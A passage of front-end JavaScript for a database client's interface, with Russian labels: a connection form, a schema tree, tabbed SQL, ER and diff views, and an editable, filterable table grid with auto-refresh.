    const noCloud = el('input'); noCloud.type = 'checkbox'; noCloud.checked = !!c.noCloud;
    const noCloudLabel = el('label', 'db-check db-check-warn'); noCloudLabel.append(noCloud, document.createTextNode(' Не отправлять данные во внешние модели (AI-DB получит только структуру)'));
    f.appendChild(noCloudLabel);
    const syncType = () => {
      const t = typeSel.value;
      hostWrap.style.display = t === 'sqlite' ? 'none' : '';
      sqliteWrap.style.display = t === 'sqlite' ? '' : 'none';
      sshLabel.style.display = t === 'sqlite' ? 'none' : '';
      sshWrap.style.display = (t !== 'sqlite' && sshOn.checked) ? '' : 'none';
      sslInsLabel.style.display = (t !== 'sqlite' && ssl.checked) ? '' : 'none';
    };
    const DEF_PORTS = new Set(Object.values(DB_DEF_PORT).filter(Boolean));
    typeSel.onchange = () => { if (!port.value || DEF_PORTS.has(+port.value)) port.value = DB_DEF_PORT[typeSel.value] || ''; syncType(); };
    sshOn.onchange = syncType; syncType();
    const collect = () => {
      const o = { id: c.id, name: name.value.trim(), type: typeSel.value, category: getCategory(), readOnly: ro.checked, color: colorSel.value, isProd: prod.checked, noCloud: noCloud.checked };
      if (typeSel.value === 'sqlite') { o.file = file.value.trim(); o.database = o.file; }
      else { o.host = host2.value.trim(); o.port = +port.value || DB_DEF_PORT[typeSel.value]; o.user = user.value.trim(); o.database = database.value.trim(); o.ssl = ssl.checked; o.sslInsecure = sslIns.checked; o.sshEnabled = sshOn.checked; o.sshHost = sshHost.value.trim(); o.sshPort = +sshPort.value || 22; o.sshUser = sshUser.value.trim(); if (sshPass.value) o.sshPassword = sshPass.value; }
      if (pass.value) o.password = pass.value;
      if (c.source) o.source = c.source; // метка «создано из контейнера X» — для дедупа повторных кликов
      // черновик из удалённых «Контейнеров» несёт уже-шифрованные SSH-секреты rh-профиля —
      // проносим их через тест/сохранение, если пользователь не ввёл свои
      if (c.sshPassEnc && !sshPass.value) o.sshPassEnc = c.sshPassEnc;
      if (c.sshKeyEnc) o.sshKeyEnc = c.sshKeyEnc;
      return o;
    };
    const row = el('div', 'gm-actions'); row.style.marginTop = '12px';
    const status = el('span', 'db-test-status');
    const test = el('button', 'btn', 'Тест');
    test.onclick = async () => { status.textContent = 'Проверяю…'; status.className = 'db-test-status'; const r = await lite.db.test(collect()); if (r.ok) { status.textContent = '✓ ' + (r.version || 'подключение успешно'); status.classList.add('ok'); } else { status.textContent = '✕ ' + (r.error || 'не удалось'); status.classList.add('err'); } };
    const save = el('button', 'btn primary', 'Сохранить');
    save.onclick = async () => { const o = collect(); if (!o.name) { toast('Введи имя', { kind: 'err' }); return; } const r = await lite.db.save(o); if (r && r.error) { toast(r.error, { kind: 'err' }); return; } close(); applySavedConn(r && r.connection); renderDbPanel(); };
    const cancel = el('button', 'btn', 'Отмена'); cancel.onclick = close;
    row.append(test, save, cancel); f.appendChild(row); f.appendChild(status);
  }

  // ============================================================ workspace (IDE layout)
  async function renderDbWorkspace(body) {
    destroyChartsIn(body);   // см. renderDbPanel
    body.innerHTML = '';
    const ide = el('div', 'db-ide');
    // --- sidebar ---
    const side = el('div', 'db-side'); side.style.flexBasis = (dbUi.sideW || 240) + 'px';
    const head = el('div', 'db-ws-head');
    if (dbActiveConn.color) head.style.borderBottom = `2px solid ${dbActiveConn.color}`;
    const back = iconBtn('drow-act', 'chevron-left', 'К списку подключений (вкладка останется открытой)', 16);
    back.onclick = () => { snapshotCurrent(); destroyAllEditors(); stopAutoRef(); connListMode = true; renderDbPanel(); };
    const statusDot = el('span', 'db-status-dot'); statusDot.title = 'Проверка соединения…';
    head.append(back, statusDot, icon('database', 15), el('span', 'db-ws-name', dbActiveConn.name));
    if (dbActiveConn.readOnly) head.appendChild(el('span', 'db-ro-badge', 'RO'));
    if (dbActiveConn.isProd) head.appendChild(el('span', 'db-prod-badge', 'PROD'));
    side.appendChild(head);
    const pingNow = () => { statusDot.className = 'db-status-dot'; lite.db.ping(dbActiveId).then((r) => { if (r && r.ok) { statusDot.classList.add('ok'); statusDot.title = r.busy ? 'Соединение активно (выполняется запрос)' : 'Соединение активно'; } else { statusDot.classList.add('err'); statusDot.title = 'Нет соединения: ' + ((r && r.error) || '') + ' — клик для переподключения'; } }); };
    statusDot.onclick = async () => { statusDot.className = 'db-status-dot'; statusDot.title = 'Переподключение…'; const r = await lite.db.reconnect(dbActiveId); if (r && r.ok) { toast('Переподключено'); dbSchema = null; dbColsCache = null; dbObjectsCache = null; metaCache.clear(); aiExtrasByConn.delete(dbActiveId); invalidateTableCaches(); pingNow(); renderDbWorkspace(body); } else { statusDot.classList.add('err'); toast((r && r.error) || 'Не удалось', { kind: 'err' }); } };
    pingNow();
    const tools = el('div', 'db-side-tools');
    const tNewSql = iconBtn('drow-act', 'terminal', 'Новый SQL-запрос', 15); tNewSql.onclick = () => openSqlTab();
    const tEr = iconBtn('drow-act', 'graph', 'ER-диаграмма', 15); tEr.onclick = () => openErTab();
    const tQb = iconBtn('drow-act', 'filter', 'Конструктор запроса', 15); tQb.onclick = () => openBuilderTab();
    const tDiff = iconBtn('drow-act', 'diff', 'Сравнить схемы', 15); tDiff.onclick = () => openDiffTab();
    const tRefresh = iconBtn('drow-act', 'refresh', 'Обновить схему (дерево объектов)', 15); tRefresh.onclick = () => { dbSchema = null; dbColsCache = null; dbObjectsCache = null; metaCache.clear(); dbRelationsCache = null; aiExtrasByConn.delete(dbActiveId); invalidateTableCaches(); renderDbWorkspace(body); };
    tools.append(tNewSql, tEr, tQb, tDiff, tRefresh);
    side.appendChild(tools);
    const search = el('input', 'db-tree-search'); search.placeholder = 'Поиск объекта…'; search.value = dbUi.treeSearch || '';
    side.appendChild(search);
    const tree = el('div', 'db-tree'); side.appendChild(tree);
    // --- gutter ---
    const gut = el('div', 'db-side-gutter');
    // --- main: outer-level tabs (Рабочий стол / AI-DB), shared tree on the left ---
    const main = el('div', 'db-main');
    const wsTabs = el('div', 'db-ws-tabs');
    const deskBtn = el('button', 'db-ws-tab'); deskBtn.append(icon('columns', 14), el('span', null, 'Рабочий стол'));
    const aiBtn = el('button', 'db-ws-tab'); aiBtn.append(icon('sparkles', 14), el('span', null, 'AI-DB'));
    wsTabs.append(deskBtn, aiBtn); main.appendChild(wsTabs);
    const deskWrap = el('div', 'db-ws-view');
    const tabbar = el('div', 'db-tabbar'); tabbar.id = 'db-tabbar'; deskWrap.appendChild(tabbar);
    const tabbody = el('div', 'db-tabbody'); tabbody.id = 'db-tabbody'; deskWrap.appendChild(tabbody);
    const aiWrap = el('div', 'db-ws-view db-ai-view hidden'); aiWrap.id = 'db-ai-view';
    main.append(deskWrap, aiWrap);
    ide.append(side, gut, main);
    body.appendChild(ide);

    const setWsView = (v) => {
      wsView = v;
      deskBtn.classList.toggle('on', v === 'desk'); aiBtn.classList.toggle('on', v === 'ai');
      deskWrap.classList.toggle('hidden', v !== 'desk'); aiWrap.classList.toggle('hidden', v !== 'ai');
      if (v === 'ai') { stopAutoRef(); renderAiChat(aiWrap); } else startAutoRef();
    };
    deskBtn.onclick = () => setWsView('desk'); aiBtn.onclick = () => setWsView('ai');
    setWsViewFn = setWsView;

    sidebarGutter(gut, side);
    search.oninput = () => { dbUi.treeSearch = search.value; renderTree(tree, search.value.trim().toLowerCase()); };

    const seq = ++dbRenderSeq;
    if (!dbSchema) {
      tree.innerHTML = '<div class="git-loading">Чтение схемы…</div>';
      const r = await lite.db.schema(dbActiveId);
      if (seq !== dbRenderSeq) return;
      if (r.error) { tree.innerHTML = ''; tree.appendChild(el('div', 'docker-err', r.error)); return; }
      dbSchema = r;
      // ответ, пришедший после переключения на другую базу, — не её (иначе автокомплит и AI-DB видели чужую схему)
      const wsConn = dbActiveId;
      lite.db.columns(wsConn).then((cr) => { if (dbActiveId === wsConn && cr && !cr.error) { dbColsCache = cr.columns || {}; refreshOpenSqlSchemas(); } });
      lite.db.objects(wsConn).then((o) => { if (dbActiveId === wsConn && o && !o.error) { dbObjectsCache = o; const tr = $('#db-tree-root') || tree; renderTree(tr, (dbUi.treeSearch || '').trim().toLowerCase()); } });
    }
    tree.id = 'db-tree-root';
    renderTree(tree, (search.value || '').trim().toLowerCase());
    renderTabBar(tabbar, tabbody);
    renderTabBody(tabbody);
    startAutoRef();
    setWsView(wsView || 'desk');
  }

  function sidebarGutter(gut, side) {
    gut.onmousedown = (e) => {
      e.preventDefault();
      const startX = e.clientX, startW = side.getBoundingClientRect().width;
      const move = (ev) => { const w = Math.max(160, Math.min(520, startW + ev.clientX - startX)); side.style.flexBasis = w + 'px'; dbUi.sideW = w; };
      const up = () => { document.removeEventListener('mousemove', move); document.removeEventListener('mouseup', up); saveDbUi(); };
      document.addEventListener('mousemove', move); document.addEventListener('mouseup', up);
    };
  }

  // ---- tree (schema → folders → tables → columns)
  function renderTree(tree, filter) {
    tree.innerHTML = '';
    if (!dbSchema || !dbSchema.schemas || !dbSchema.schemas.length) { tree.appendChild(el('div', 'docker-empty', 'Нет таблиц.')); return; }
    for (const sch of dbSchema.schemas) {
      const tables = sch.tables.filter((t) => !t.view);
      const views = sch.tables.filter((t) => t.view);
      const matchT = (arr) => filter ? arr.filter((t) => t.name.toLowerCase().includes(filter)) : arr;
      const ft = matchT(tables), fv = matchT(views);
      if (filter && !ft.length && !fv.length) continue;
      tree.appendChild(schemaBlock(sch, ft, fv, !!filter));
    }
    highlightTreeActive();
  }
  function schemaBlock(sch, tables, views, forceOpen) {
    const block = el('div', 'db-tree-sch');
    const k = dbActiveId + ':' + sch.name;
    const open = forceOpen || !(dbUi.treeOpen && dbUi.treeOpen[k] === false);
    const head = el('button', 'db-tree-schhead');
    const chev = icon(open ? 'chevron-down' : 'chevron-right', 12); chev.classList.add('dsec-chev');
    head.append(chev, icon('layers', 13), el('span', 'dsec-title', sch.name), el('span', 'dsec-count', String(tables.length + views.length)));
    const list = el('div', 'db-tree-schbody'); if (!open) list.style.display = 'none';
    if (tables.length) list.appendChild(folder('Таблицы', 'box', sch, tables));
    if (views.length) list.appendChild(folder('Представления', 'eye', sch, views));
    if (dbObjectsCache) {
      const fns = (dbObjectsCache.functions || []).filter((o) => o.schema === sch.name);
      const seqs = (dbObjectsCache.sequences || []).filter((o) => o.schema === sch.name);
      if (fns.length) list.appendChild(objectFolder('Функции', 'braces', sch, fns.map((o) => ({ name: o.name, kind: o.kind }))));
      if (seqs.length) list.appendChild(objectFolder('Секвенции', 'flag', sch, seqs.map((o) => ({ name: o.name, kind: 'sequence' }))));
    }
    head.onclick = () => {
      dbUi.treeOpen = dbUi.treeOpen || {}; const cur = !(dbUi.treeOpen[k] === false); dbUi.treeOpen[k] = !cur; saveDbUi();
      list.style.display = dbUi.treeOpen[k] ? '' : 'none';
      const nc = icon(dbUi.treeOpen[k] ? 'chevron-down' : 'chevron-right', 12); nc.classList.add('dsec-chev'); head.replaceChild(nc, head.firstChild);
    };
    block.append(head, list);
    return block;
  }
  function folder(label, ic, sch, items) {
    const wrap = el('div', 'db-tree-folder');
    const head = el('button', 'db-tree-folderhead');
    let open = true;
    const chev = icon('chevron-down', 11); chev.classList.add('dsec-chev');
    head.append(chev, icon(ic, 12), el('span', 'db-folder-name', label), el('span', 'dsec-count', String(items.length)));
    const list = el('div', 'db-tree-folderbody');
    for (const t of items) list.appendChild(tableNode(sch, t, ic));
    head.onclick = () => { open = !open; list.style.display = open ? '' : 'none'; const nc = icon(open ? 'chevron-down' : 'chevron-right', 11); nc.classList.add('dsec-chev'); head.replaceChild(nc, head.firstChild); };
    wrap.append(head, list);
    return wrap;
  }
  function tableNode(sch, t, ic) {
    const node = el('div', 'db-tree-tablewrap');
    const row = el('div', 'db-tree-table clickable'); row.dataset.tkey = (sch.name || '') + '.' + t.name;
    const exp = icon('chevron-right', 11); exp.classList.add('db-tcol-chev');
    const colsBox = el('div', 'db-tree-cols'); colsBox.style.display = 'none';
    let loaded = false;
    const toggleCols = async (e) => {
      e.stopPropagation();
      const showing = colsBox.style.display !== 'none';
      colsBox.style.display = showing ? 'none' : '';
      exp.classList.toggle('open', !showing);
      if (!showing && !loaded) { loaded = true; colsBox.innerHTML = '<div class="db-tcol-load">…</div>'; const meta = await getMeta(sch.name, t.name); colsBox.innerHTML = ''; if (meta.error) { colsBox.appendChild(el('div', 'docker-err', meta.error)); return; } for (const c of meta.columns) colsBox.appendChild(colRow(c)); }
    };
    exp.onclick = toggleCols;
    row.append(exp, icon(t.view ? 'eye' : ic, 12), el('span', 'db-table-name', t.name));
    if (!t.view && dbObjectsCache && dbObjectsCache.rowEstimates) { const est = dbObjectsCache.rowEstimates[(sch.name ? sch.name + '.' : '') + t.name]; if (est != null && est >= 0) row.appendChild(el('span', 'db-tree-est', humanCount(est))); }
    row.onclick = () => openTableTab(sch.name, t.name, !!t.view);
    row.oncontextmenu = (e) => { e.preventDefault(); tableMenu(e, sch.name, t.name); };
    node.append(row, colsBox);
    return node;
  }
  function objectFolder(label, ic, sch, items) {
    const wrap = el('div', 'db-tree-folder');
    const head = el('button', 'db-tree-folderhead'); let open = false;
    const chev = icon('chevron-right', 11); chev.classList.add('dsec-chev');
    head.append(chev, icon(ic, 12), el('span', 'db-folder-name', label), el('span', 'dsec-count', String(items.length)));
    const list = el('div', 'db-tree-folderbody'); list.style.display = 'none';
    for (const o of items) { const r = el('div', 'db-tree-table clickable'); r.append(icon(ic, 12), el('span', 'db-table-name', o.name)); r.onclick = () => openDdlTab(sch.name, o.name, o.kind); list.appendChild(r); }
    head.onclick = () => { open = !open; list.style.display = open ? '' : 'none'; const nc = icon(open ? 'chevron-down' : 'chevron-right', 11); nc.classList.add('dsec-chev'); head.replaceChild(nc, head.firstChild); };
    wrap.append(head, list);
    return wrap;
  }
  function humanCount(n) { if (n < 1000) return String(n); if (n < 1e6) return (n / 1e3).toFixed(n < 1e4 ? 1 : 0) + 'k'; return (n / 1e6).toFixed(1) + 'M'; }
  function humanBytes(n) { if (n == null) return '—'; if (n < 1024) return n + ' B'; if (n < 1048576) return (n / 1024).toFixed(1) + ' KB'; if (n < 1073741824) return (n / 1048576).toFixed(1) + ' MB'; return (n / 1073741824).toFixed(2) + ' GB'; }
  function colRow(c) {
    const r = el('div', 'db-tree-col');
    const badge = c.pk ? '🔑' : c.fk ? '↗' : '';
    if (badge) r.appendChild(el('span', 'db-col-badge', badge));
    else r.appendChild(el('span', 'db-col-badge dim', c.nullable ? '' : '•'));
    r.appendChild(el('span', 'db-col-name', c.name));
    r.appendChild(el('span', 'db-col-type', c.type));
    if (c.fk) r.title = `FK → ${c.fk.table}.${c.fk.column}`;
    return r;
  }

  async function getMeta(schema, table) {
    const key = (schema ? schema + '.' : '') + table;
    if (metaCache.has(key)) return metaCache.get(key);
    // Кэш — того подключения, для которого спрашивали: пока шёл ответ, могли переключиться на другую
    // базу, и её кэш получал чужие колонки/PK — правка в гриде одноимённой таблицы ушла бы с WHERE по чужому ключу.
    const cache = metaCache;
    const m = await lite.db.tableMeta(dbActiveId, schema, table);
    if (!m.error) cache.set(key, m);
    return m;
  }

  // ============================================================ tabs
  // У SQLite одна схема «main»: дерево открывает таблицу с ней, а палитра, ER и переходы по FK —
  // без схемы. Без нормализации одна таблица открывалась двумя вкладками.
  const normSchema = (schema) => (dbActiveConn && dbActiveConn.type === 'sqlite' ? 'main' : schema);
  function tabKeyTable(schema, table) { return 'tbl:' + (normSchema(schema) || '') + '.' + table; }
  function findTab(key) { return tabs.find((t) => t.key === key); }
  function activate(key) { if (wsView === 'ai' && setWsViewFn) setWsViewFn('desk'); activeKey = key; const body = $('#db-tabbody'); const bar = $('#db-tabbar'); if (bar) renderTabBar(bar, body); if (body) renderTabBody(body); highlightTreeActive(); }
  // mark the tree row matching the active table tab (visual aid)
  function highlightTreeActive() {
    const tree = $('#db-tree-root'); if (!tree) return;
    const t = findTab(activeKey);
    const key = (t && t.kind === 'table') ? (t.schema || '') + '.' + t.table : null;
    tree.querySelectorAll('.db-tree-table.active').forEach((r) => r.classList.remove('active'));
    if (key) { const row = tree.querySelector(`.db-tree-table[data-tkey="${(window.CSS && CSS.escape) ? CSS.escape(key) : key}"]`); if (row) row.classList.add('active'); }
  }
  function closeTab(key) {
    const i = tabs.findIndex((t) => t.key === key); if (i < 0) return;
    if (tabs[i].editor) { try { tabs[i].editor.destroy(); } catch (_) {} }
    tabs.splice(i, 1);
    if (activeKey === key) activeKey = tabs.length ? tabs[Math.max(0, i - 1)].key : null;
    const body = $('#db-tabbody'); renderTabBar($('#db-tabbar'), body); renderTabBody(body);
  }
  function openTableTab(schema, table, view) {
    schema = normSchema(schema);
    const key = tabKeyTable(schema, table);
    if (!findTab(key)) tabs.push({ key, kind: 'table', schema, table, view, title: table, page: 0, orderBy: null, orderDir: 'asc', where: '', mode: 'data' });
    recordNav(key); activate(key);
  }
  // open a table filtered by a predicate (used by FK navigation)
  function openTableFiltered(schema, table, whereSql) {
    schema = normSchema(schema);
    const key = tabKeyTable(schema, table);
    let t = findTab(key);
    if (!t) { t = { key, kind: 'table', schema, table, view: false, title: table, page: 0, orderBy: null, orderDir: 'asc', where: whereSql, mode: 'data' }; tabs.push(t); }
    else { t.where = whereSql; t.page = 0; if (pendingCount(t)) clearBuffer(t); }
    recordNav(key); activate(key);
  }
  // browser-like back/forward across table navigations
  let navStack = [], navPtr = -1, navLock = false;
  function recordNav(key) { if (navLock) return; navStack = navStack.slice(0, navPtr + 1); if (navStack[navPtr] !== key) { navStack.push(key); navPtr = navStack.length - 1; } }
  function navGo(delta) { const p = navPtr + delta; if (p < 0 || p >= navStack.length) return; navPtr = p; navLock = true; if (findTab(navStack[p])) activate(navStack[p]); navLock = false; }
  let dbRelationsCache = null;
  async function getRelations() {
    if (dbRelationsCache) return dbRelationsCache;
    const id = dbActiveId;
    const r = await lite.db.relations(id);
    const rel = (r && r.relations) || [];
    if (dbActiveId === id) dbRelationsCache = rel;   // переключились на другую базу — её кэш не трогаем
    return rel;
  }
  function openSqlTab(initialSql) {
    const key = 'sql:' + (++sqlSeq); tabs.push({ key, kind: 'sql', title: 'Запрос ' + sqlSeq, sql: initialSql || '' }); activate(key);
  }
  function openErTab() { const key = 'er'; if (!findTab(key)) tabs.push({ key, kind: 'er', title: 'ER-диаграмма' }); activate(key); }
  function openBuilderTab() { const key = 'qb:' + (++sqlSeq); tabs.push({ key, kind: 'qbuilder', title: 'Конструктор' }); activate(key); }
  function openDiffTab() { const key = 'diff'; if (!findTab(key)) tabs.push({ key, kind: 'diff', title: 'Сравнение' }); activate(key); }
  function openDdlTab(schema, table, objKind) { const key = 'ddl:' + (objKind || '') + ':' + (schema || '') + '.' + table; if (!findTab(key)) tabs.push({ key, kind: 'ddl', schema, table, objKind, title: 'DDL: ' + table }); activate(key); }

  function renderTabBar(bar, _body) {
    if (!bar) return; bar.innerHTML = '';
    if (!tabs.length) { bar.appendChild(el('span', 'db-tab-empty', 'Откройте таблицу в дереве или создайте SQL-запрос')); return; }
    for (const t of tabs) {
      const tab = el('div', 'db-tab' + (t.key === activeKey ? ' on' : ''));
      const kindIc = t.kind === 'sql' ? 'terminal' : t.kind === 'er' ? 'graph' : t.kind === 'diff' ? 'diff' : t.kind === 'qbuilder' ? 'filter' : t.kind === 'ddl' ? 'file' : (t.view ? 'eye' : 'box');
      tab.append(icon(kindIc, 12), el('span', 'db-tab-title', t.title));
      const x = iconBtn('db-tab-x', 'x', 'Закрыть', 11); x.onclick = (e) => { e.stopPropagation(); closeTab(t.key); };
      tab.appendChild(x);
      tab.onclick = () => { if (t.key !== activeKey) activate(t.key); };
      bar.appendChild(tab);
    }
  }
  function renderTabBody(body) {
    if (!body) return;
    ++dbRenderSeq;
    // редактор ушедшей SQL-вкладки иначе оставался живым вне DOM (слушатели документа/окна у EditorView);
    // активная SQL-вкладка всё равно пересоздаёт свой в renderSqlTab, текст хранится в t.sql
    destroyAllEditors();
    body.innerHTML = '';
    saveSession();
    const t = findTab(activeKey);
    if (!t) { body.appendChild(el('div', 'db-tab-empty-body', 'Нет открытых вкладок')); return; }
    if (t.kind === 'table') renderTableTab(body, t);
    else if (t.kind === 'sql') renderSqlTab(body, t);
    else if (t.kind === 'ddl') renderDdlTab(body, t);
    else if (t.kind === 'er') renderErTab(body, t);
    else if (t.kind === 'qbuilder') renderBuilderTab(body, t);
    else if (t.kind === 'diff') renderDiffTab(body, t);
  }
  function destroyAllEditors() { for (const t of tabs) if (t.editor) { try { t.editor.destroy(); } catch (_) {} t.editor = null; } }
  function refreshOpenSqlSchemas() { /* schema arrives async; re-render active SQL tab to enable autocomplete */ const t = findTab(activeKey); if (t && t.kind === 'sql') renderTabBody($('#db-tabbody')); }

  // ============================================================ TABLE tab (data / structure / ddl)
  async function renderTableTab(body, t) {
    const seq = ++dbRenderSeq;
    const connId = dbActiveId;
    const bar = el('div', 'db-tablebar');
    const modes = el('div', 'db-modes');
    for (const [k, lbl] of [['data', 'Данные'], ['structure', 'Структура']]) {
      const b = el('button', 'db-mode' + (t.mode === k ? ' on' : '')); b.textContent = lbl; b.onclick = () => { if (t.mode !== k) { t.mode = k; renderTabBody($('#db-tabbody')); } }; modes.appendChild(b);
    }
    const ddlBtn = el('button', 'db-mode'); ddlBtn.textContent = 'DDL'; ddlBtn.onclick = () => openDdlTab(t.schema, t.table); modes.appendChild(ddlBtn);
    const nav = el('div', 'db-nav');
    const navB = iconBtn('drow-act', 'chevron-left', 'Назад (история переходов)', 14); navB.disabled = navPtr <= 0; navB.onclick = () => navGo(-1);
    const navF = iconBtn('drow-act', 'chevron-right', 'Вперёд', 14); navF.disabled = navPtr >= navStack.length - 1; navF.onclick = () => navGo(1);
    nav.append(navB, navF); bar.appendChild(nav);
    bar.appendChild(modes);
    const titleEl = el('span', 'db-table-title', t.table); titleEl.dataset.noI18n = '';
    bar.appendChild(titleEl);
    if (t.mode !== 'structure') {
      const colsBtn = iconBtn('drow-act', 'columns', 'Столбцы (скрыть/показать, порядок)', 14); colsBtn.onclick = (e) => openColumnsMenu(e, t);
      const chart = iconBtn('drow-act', 'graph', 'График', 14); chart.onclick = () => { if (t.lastResult) openChart(t.lastResult.columns, t.lastResult.colTypes, t.lastResult.rows); };
      const exp = iconBtn('drow-act', 'download', 'Экспорт / копирование таблицы', 14); exp.onclick = () => exportTable(t);
      bar.append(colsBtn, chart, exp, autoRefWidget(t));   // single (merged) refresh control lives here
    } else {
      const chart = iconBtn('drow-act', 'graph', 'График', 14); chart.onclick = () => { if (t.lastResult) openChart(t.lastResult.columns, t.lastResult.colTypes, t.lastResult.rows); };
      bar.append(chart);
    }
    body.appendChild(bar);

    if (t.mode === 'structure') { renderStructure(body, t); return; }

    t.buffer = t.buffer || { edits: {}, deletes: new Set(), inserts: [] };
    // any pending change blocks a reload that would silently drop it
    const guard = (fn) => guardPending(t, fn);

    // filter bar
    const fbar = el('div', 'db-filterbar');
    fbar.appendChild(el('span', 'db-filter-label', 'WHERE'));
    const fin = el('input', 'db-filter-input'); fin.placeholder = 'например: amount > 5 AND staff_id = 1'; fin.value = t.where || '';
    const applyF = () => guard(() => { t.where = fin.value.trim(); t.page = 0; renderTabBody($('#db-tabbody')); });
    fin.onkeydown = (e) => { if (e.key === 'Enter') applyF(); };
    const fapply = el('button', 'btn db-filter-go', 'Применить'); fapply.onclick = applyF;
    const fclear = iconBtn('drow-act', 'x', 'Сбросить фильтр', 13); fclear.onclick = () => guard(() => { fin.value = ''; t.where = ''; t.page = 0; renderTabBody($('#db-tabbody')); });
    fbar.append(fin, fapply, fclear);
    body.appendChild(fbar);

    const changesHost = el('div', 'db-changes-host'); body.appendChild(changesHost);
    const gridWrap = el('div', 'db-grid-host'); body.appendChild(gridWrap);
    const pager = el('div', 'db-pager'); body.appendChild(pager);

    // local cache: a plain tab switch reuses t.lastResult; a genuine param change (page/sort/filter),
    // the Обновить button, or the auto-refresh timer set t._force to re-query the backend.
    const dataKey = JSON.stringify({ p: t.page, ob: t.orderBy, od: t.orderDir, w: t.where || '' });
    // Страховка: пока в буфере есть правки, строки НЕ перезапрашиваем ни по какому поводу (сброс кэшей
    // после коммита на соседней вкладке, «Обновить схему», переподключение). Правки адресуются номером
    // строки, и после перезапроса «Применить» ушло бы в WHERE pk чужих строк.
    const keepForEdits = pendingCount(t) > 0 && t.lastResult && !t.lastResult.error;
    const useCache = keepForEdits || (!t._force && t.lastResult && !t.lastResult.error && t._dataKey === dataKey);
    let r;
    if (useCache) { r = t.lastResult; }
    else {
      gridWrap.innerHTML = '<div class="git-loading">Загрузка…</div>';
      r = await lite.db.tableData(connId, t.schema, t.table, { limit: DB_PAGE, offset: t.page * DB_PAGE, orderBy: t.orderBy, orderDir: t.orderDir, where: t.where });
      if (seq !== dbRenderSeq || dbActiveId !== connId || !dbActiveConn) return;
      gridWrap.innerHTML = '';
      if (r.error) { gridWrap.appendChild(el('div', 'docker-err', r.error)); return; }
      t.lastResult = r; t._dataKey = dataKey;
    }
    t._force = false;
    gridWrap.innerHTML = '';
    const meta = metaCache.get((t.schema ? t.schema + '.' : '') + t.table) || await getMeta(t.schema, t.table);
    if (seq !== dbRenderSeq || dbActiveId !== connId || !dbActiveConn) return;
    const editable = !dbActiveConn.readOnly && !t.view && meta && !meta.error && meta.columns.some((c) => c.pk);
    const pkNames = (meta && meta.columns ? meta.columns.filter((c) => c.pk).map((c) => c.name) : []);
    // column order / visibility / widths persisted per tab by NAME → resolve to indices for the grid
    const colMap = colStateForGrid(t, r.columns);
    const grid = makeGrid({
      columns: r.columns, colTypes: r.colTypes, rows: r.rows,
      colOrder: colMap.order, hiddenCols: colMap.hidden, colWidths: colMap.widths,
      onColWidth: (ci, px) => { t.colW = t.colW || {}; if (px == null) delete t.colW[r.columns[ci]]; else t.colW[r.columns[ci]] = px; },
      sortState: t.orderBy ? { col: t.orderBy, dir: t.orderDir } : null,
      onSort: (col) => guard(() => { if (t.orderBy === col) t.orderDir = t.orderDir === 'asc' ? 'desc' : 'asc'; else { t.orderBy = col; t.orderDir = 'asc'; } t.page = 0; renderTabBody($('#db-tabbody')); }),
      meta, editable, buffer: editable ? t.buffer : null, pkNames,
      fkCols: new Set((meta && meta.columns ? meta.columns.filter((c) => c.fk).map((c) => c.name) : [])),
      onBufferChange: () => renderChangesBar(t, meta, changesHost),
      onSelStats: (st) => { selFoot.textContent = fmtStats(st); selFoot.classList.toggle('on', !!st); },
      onHeaderMenu: (ev, colName) => headerMenu(ev, colName, t, meta),
      onCellMenu: (e, val, colName, rowValues, ri, selInfo) => cellMenu(e, val, colName, rowValues, t, r.columns, ri, meta, null, selInfo),
    });
    gridWrap.appendChild(grid.element);
    const selFoot = el('div', 'db-selfoot'); body.appendChild(selFoot);
    if (editable) { const addb = iconBtn('drow-act', 'plus', 'Добавить строку', 14); addb.onclick = () => grid.addInsertRow(); bar.append(addb); }
    renderChangesBar(t, meta, changesHost);

    const totalNum = r.total != null && !Number.isNaN(r.total) ? r.total : null;
    pager.appendChild(el('span', 'db-pageinfo', `${r.rows.length ? t.page * DB_PAGE + 1 : 0}–${t.page * DB_PAGE + r.rows.length} из ${totalNum != null ? totalNum : '?'}`));
    const prev = iconBtn('drow-act', 'chevron-left', 'Назад', 13); prev.disabled = t.page <= 0; prev.onclick = () => guard(() => { if (t.page > 0) { t.page--; renderTabBody($('#db-tabbody')); } });
    const next = iconBtn('drow-act', 'chevron-right', 'Вперёд', 13);
    next.disabled = r.rows.length < DB_PAGE || (totalNum != null && (t.page + 1) * DB_PAGE >= totalNum);
    next.onclick = () => guard(() => { t.page++; renderTabBody($('#db-tabbody')); });
    pager.append(prev, next);
    if (t.where) pager.appendChild(el('span', 'db-pager-note', 'фильтр активен'));
    const hiddenN = t.hidden ? t.hidden.size : 0;
    if (hiddenN) pager.appendChild(el('span', 'db-pager-note2', `скрыто колонок: ${hiddenN}`));
  }

  // ---- merged refresh + auto-refresh interval control (DataGrip-style)
  function autoRefWidget(t) {
    const wrap = el('div', 'db-autoref');
    const refr = iconBtn('drow-act', 'refresh', 'Обновить данные', 14); refr.onclick = () => guardPending(t, () => { t._force = true; renderTabBody($('#db-tabbody')); });
    const intBtn = el('button', 'db-autoref-int' + (autoRefSec > 0 ? ' on' : ''));
    intBtn.append(icon(autoRefSec > 0 ? 'clock' : 'clock', 12), el('span', null, autoRefSec > 0 ? fmtInterval(autoRefSec) : 'авто'));
    intBtn.title = 'Автообновление таблицы';
    const PRESETS = [5, 10, 30, 60, 300];
    const pick = (s) => { setAutoRef(s); renderTabBody($('#db-tabbody')); };
    intBtn.onclick = (e) => {
      e.stopPropagation();
      const items = [
        { label: (autoRefSec <= 0 ? '✓ ' : '') + 'Пауза / выкл', action: () => pick(0) },
        { sep: true },
        ...PRESETS.map((s) => ({ label: (autoRefSec === s ? '✓ ' : '') + fmtInterval(s), action: () => pick(s) })),
        { sep: true },
        { label: 'Свой интервал…', action: () => showPrompt('Автообновление', 'Интервал в секундах:', String(autoRefSec || 15), (val) => { const s = Math.max(1, Math.round(+val || 0)); if (s) pick(s); }) },
      ];
      showMenu(e.clientX, e.clientY, items);
    };
    wrap.append(refr, intBtn);
    return wrap;
  }

  // ---- per-tab column order / visibility / widths (stored by name) → grid indices
  function colStateForGrid(t, columns) {
    const idx = new Map(columns.map((c, i) => [c, i]));
    let order = (t.colOrder && t.colOrder.length ? t.colOrder.filter((n) => idx.has(n)).map((n) => idx.get(n)) : columns.map((_, i) => i));
    for (let i = 0; i < columns.length; i++) if (!order.includes(i)) order.push(i);
    const hidden = new Set([...(t.hidden || [])].map((n) => idx.get(n)).filter((i) => i != null));
    const widths = {}; if (t.colW) for (const [n, px] of Object.entries(t.colW)) if (idx.has(n)) widths[idx.get(n)] = px;
    return { order, hidden, widths };
  }
  function openColumnsMenu(e, t) {
    const cols = (t.lastResult && t.lastResult.columns) || [];
